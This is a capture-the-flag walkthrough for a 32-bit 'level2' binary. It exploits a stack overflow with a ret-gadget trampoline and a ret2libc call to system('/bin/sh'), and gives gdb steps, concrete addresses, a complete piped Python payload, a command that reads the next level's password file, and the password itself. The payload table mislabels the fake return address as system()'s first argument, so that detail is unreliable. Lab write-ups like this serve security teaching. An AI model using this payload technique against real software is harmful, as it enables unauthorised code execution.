# Intro

This guide describes the process used to exploit a buffer overflow vulnerability in the `level2` executable. The procedure relies on Return-Oriented Programming (ROP) techniques to bypass a custom security filter and redirect execution flow into `libc`.

The objective is to execute `system("/bin/sh")` and obtain shell access.

# Exploit

The `level2` challenge is solved through a stack-based buffer overflow combined with a Return-Oriented Programming (ROP) bypass.

Unlike previous levels, the binary contains a protection mechanism that prevents direct jumps to memory addresses beginning with `0xb`.

Because `libc` functions such as `system()` reside inside the `0xb...` memory range, a standard ret2libc attack is blocked.

To bypass this restriction, execution is first redirected to a `ret` instruction located inside the executable itself. The `ret` instruction then redirects execution to `system()` after the security check has already passed.

---

# Type of Exploit

## Return-Oriented Programming (ROP)

The vulnerability exploited in this challenge is a stack-based buffer overflow allowing execution flow manipulation through stack corruption.

The binary allows overwriting of:

- local stack variables
- the saved Frame Pointer (`EBP`)
- the saved Return Address (`EIP`)

A ROP gadget is used to bypass the binary's address validation filter.

---

# Step by step

## Step 0 – Determine the Buffer Offset

The exact distance between the beginning of the user-controlled buffer and the saved Return Address (`EIP`) must be identified.

This offset may be calculated through:

- disassembly analysis
- debugger inspection

With `gdb` we need to run

```bash
gdb ./level2
```

and inside the debugger

```bash
run <<< $(python -c 'print("A"*80 + "BBBB")')
```

where 80 is an arbitraty number. The aim is to see when the buffer overflows. So we can start with a lower number here and slowly raise it until we reached the buffer size. 

When after executing the command 

```bash
info registers
```

the value `eip            0x8048542	0x8048542 <main+3>` is visible, the buffer was not yet overwritten. With the multiple `A`'s with 4 times `B` in the input we want to see something like 

```bash
ebp            0x41414141	0x41414141
[...]
eip            0x42424242	0x42424242
```

`41` indicates the `A`'s and `42` the `B`'s of the input. The buffer has a length of 72 bytes, the ebp of 4 bytes and the eip also of 4 bytes.

For this binary, the offset to the instruction pointer is determined to be:

```text
80 bytes
```
This will overwrite the buffer and ebp. Our next goal is now to identify the address that we want to overwrite eip with.

---

## Step 1 – Analyze the Security Filter

Look at disassembly to find the protective filter.

```bash
objdump -d level2
```

In disassemby of function `<p>` we find:

```bash
 80484ed:	e8 ce fe ff ff       	call   80483c0 <gets@plt>
 80484f2:	8b 45 04             	mov    0x4(%ebp),%eax
 80484f5:	89 45 f4             	mov    %eax,-0xc(%ebp)
 80484f8:	8b 45 f4             	mov    -0xc(%ebp),%eax
 80484fb:	25 00 00 00 b0       	and    $0xb0000000,%eax
 8048500:	3d 00 00 00 b0       	cmp    $0xb0000000,%eax
 8048505:	75 20                	jne    8048527 <p+0x53>
 8048507:	b8 20 86 04 08       	mov    $0x8048620,%eax
 804850c:	8b 55 f4             	mov    -0xc(%ebp),%edx
 804850f:	89 54 24 04          	mov    %edx,0x4(%esp)
 8048513:	89 04 24             	mov    %eax,(%esp)
 8048516:	e8 85 fe ff ff       	call   80483a0 <printf@plt>
 804851b:	c7 04 24 01 00 00 00 	movl   $0x1,(%esp)
 8048522:	e8 a9 fe ff ff       	call   80483d0 <_exit@plt>
```

The executable validates the overwritten return address before execution continues.

The protection logic behaves similarly to:

```c
if ((ret_address & 0xb0000000) == 0xb0000000)
{
    printf("(%p)\n", ret_address);
    exit(1);
}
```

This prevents direct jumps into memory regions beginning with:

```text
0xb...
```

Because `libc` resides in this range, direct execution of `system()` is blocked.


---

## Step 2 – Locate a Valid `ret` Gadget

A `ret` instruction located inside the executable itself must be identified.

Because executable code resides in the `0x08...` memory range, it passes the security filter.

We can find one in the end of `<p>` function using the same disassembly:

```bash
 804853d:	c9                   	leave  
 804853e:	c3                   	ret 
```

The selected gadget address is:

```text
0x0804853e
```

This gadget acts as a trampoline that redirects execution after the validation check succeeds.

---

## Step 3 – Locate the Address of `system()`

The address of the `system()` function inside `libc` must be identified.

With `gdb` we need to run

```bash
gdb ./level2
```

and inside the debugger

```bash
 start
 print system
```

Address used:

```text
0xb7e6b060
```

This function will execute shell commands.

---

## Step 4 – Locate the `"/bin/sh"` String

A valid pointer to the `"/bin/sh"` string must be supplied as the first argument to `system()`.

To find address of such a string we will do blanket search over all included librarys.

To display all included librarys at runtime:

```bash
gdb ./level2
```

and inside the debugger

```bash
 start
 info proc mappings
```

This returns something similar to:
```bash
process 5919
Mapped address spaces:

	Start Addr   End Addr       Size     Offset objfile
	 0x8048000  0x8049000     0x1000        0x0 /home/user/level2/level2
	 0x8049000  0x804a000     0x1000        0x0 /home/user/level2/level2
	0xb7e2b000 0xb7e2c000     0x1000        0x0 
	0xb7e2c000 0xb7fcf000   0x1a3000        0x0 /lib/i386-linux-gnu/libc-2.15.so
	0xb7fcf000 0xb7fd1000     0x2000   0x1a3000 /lib/i386-linux-gnu/libc-2.15.so
	0xb7fd1000 0xb7fd2000     0x1000   0x1a5000 /lib/i386-linux-gnu/libc-2.15.so
	0xb7fd2000 0xb7fd5000     0x3000        0x0 
	0xb7fdb000 0xb7fdd000     0x2000        0x0 
	0xb7fdd000 0xb7fde000     0x1000        0x0 [vdso]
	0xb7fde000 0xb7ffe000    0x20000        0x0 /lib/i386-linux-gnu/ld-2.15.so
	0xb7ffe000 0xb7fff000     0x1000    0x1f000 /lib/i386-linux-gnu/ld-2.15.so
	0xb7fff000 0xb8000000     0x1000    0x20000 /lib/i386-linux-gnu/ld-2.15.so
	0xbffdf000 0xc0000000    0x21000        0x0 [stack]
```

To scan all libraries globally, start at the lowest library address `(0xb7e2c000)` and define a search range of `2000000 bytes` to ensure full coverage

```bash
  find 0xb7e2c000, +2000000, "/bin/sh"
```

Address used:

```text
0xb7f8cc58
```

---

## Step 5 – Convert Addresses to Little-Endian Format

Because the binary is compiled for the `elf32-i386` architecture, all memory addresses must be written in little-endian byte order.

| Name | Address | Little-Endian Representation |
|---|---|---|
| `ret` in `<p>` | `0x0804853e` | `\x3e\x85\x04\x08` |
| `system` | `0xb7e6b060` | `\x60\xb0\xe6\xb7` |
| `/bin/sh/`| `0xb7f8cc58` | `\x58\xcc\xf8\xb7` |

---

## Step 6 – Construct the Payload

The exploit payload must be carefully aligned so that execution flow continues correctly after the ROP gadget executes.

In older 32-bit environments, the cdecl calling convention is used. Parameters are passed entirely on the stack rather than in registers.

To redirect control flow directly to system() in a 32-bit environment, the stack must manually replicate a standard cdecl call frame. Upon entry, the stack pointer (ESP) must point to a precise sequence of 4-byte values:

* ESP + 0 (Return Address): The top of the stack must contain a 4-byte return address. Because system() assumes it was invoked via a call instruction, it expects this value to be the location where execution resumes after completion. Providing an invalid pointer here will cause a crash upon function exit.

* ESP + 4 (Command Pointer): Directly above the return address sits the primary argument. This must be a valid memory address referencing a null-terminated ASCII string (such as "/bin/sh") that defines the command for the shell to execute.

Correctly structuring this layout ensures the function resolves its parameter without corrupting the execution state.

Payload structure:

| Offset | Content | Description |
|---|---|---|
| `0 - 79` | `"A" * 80` | Buffer padding. Overwrites buffer and EBP |
| `80 - 83` | `0x0804853e` | Overwritten EIP (`ret` gadget), To this address execution jump after ovrload |
| `84 - 87` | `0xb7e6b060` | Address of `system()`, To this address execution jumps after `ret` gadget |
| `88 - 91` | `"JUNK"` | Fake return address, This is the first argument for `system()` syscall. Value here is not important size needs to be 4 bytes(32 bit OS) |
| `92 - 95` | `0xb7f8cc58` | Pointer to `"/bin/sh"`, This is the second argument for `system()` syscall |
---

## Step 7 – Execute the Exploit Payload

The payload may be generated using Python and piped into the executable. The payload overflows a Stack.

Example command:

```bash
(python -c 'import struct, sys; \
ret = struct.pack("<I", 0x0804853e); \
sys_addr = struct.pack("<I", 0xb7e6b060); \
sh_ptr = struct.pack("<I", 0xb7f8cc58); \
payload = "A"*80 + ret + sys_addr + "JUNK" + sh_ptr; \
sys.stdout.write(payload)'; cat) | ./level2
```

After this you need to press enter (with or without input doesn't matter).
---

### Payload Breakdown

| Component | Purpose |
|---|---|
| `"A"*80` | Reaches the saved EIP |
| `ret` gadget | Bypasses the address filter |
| `system()` | Executes shell commands |
| `"JUNK"` | Placeholder return address |
| `"/bin/sh"` pointer | Argument passed to `system()` |

---

### Stack Layout Before Overflow

```text
| Buffer              |
| Saved EBP           |
| Saved Return Address|
```

---

### Stack Layout After Overflow

```text
| AAAAAAAAAAAAAAAA... |
| Overwritten EBP     |
| 0x0804853e          |
| 0xb7e6b060          |
| JUNK                |
| 0xb7f8cc58          |
```

## Step 8 – Retrieve the Password

After successful exploitation, an interactive shell is spawned.

The password for the next level may then be retrieved.

Example command:

```bash
cat /home/user/level3/.pass
```

# Why the Exploit Works

The exploit succeeds because:

- the program does not validate input length
- stack memory corruption is possible
- execution flow can be redirected
- the security filter validates only the first jump
- the ROP gadget performs an additional uncontrolled jump

The protection mechanism fails because it does not account for chained execution through ROP instructions.

# Pass

```text
492deb0e7d14c4b5695173cca843c4384fe52d0857c2b0718e1a521a4d33ec02
```


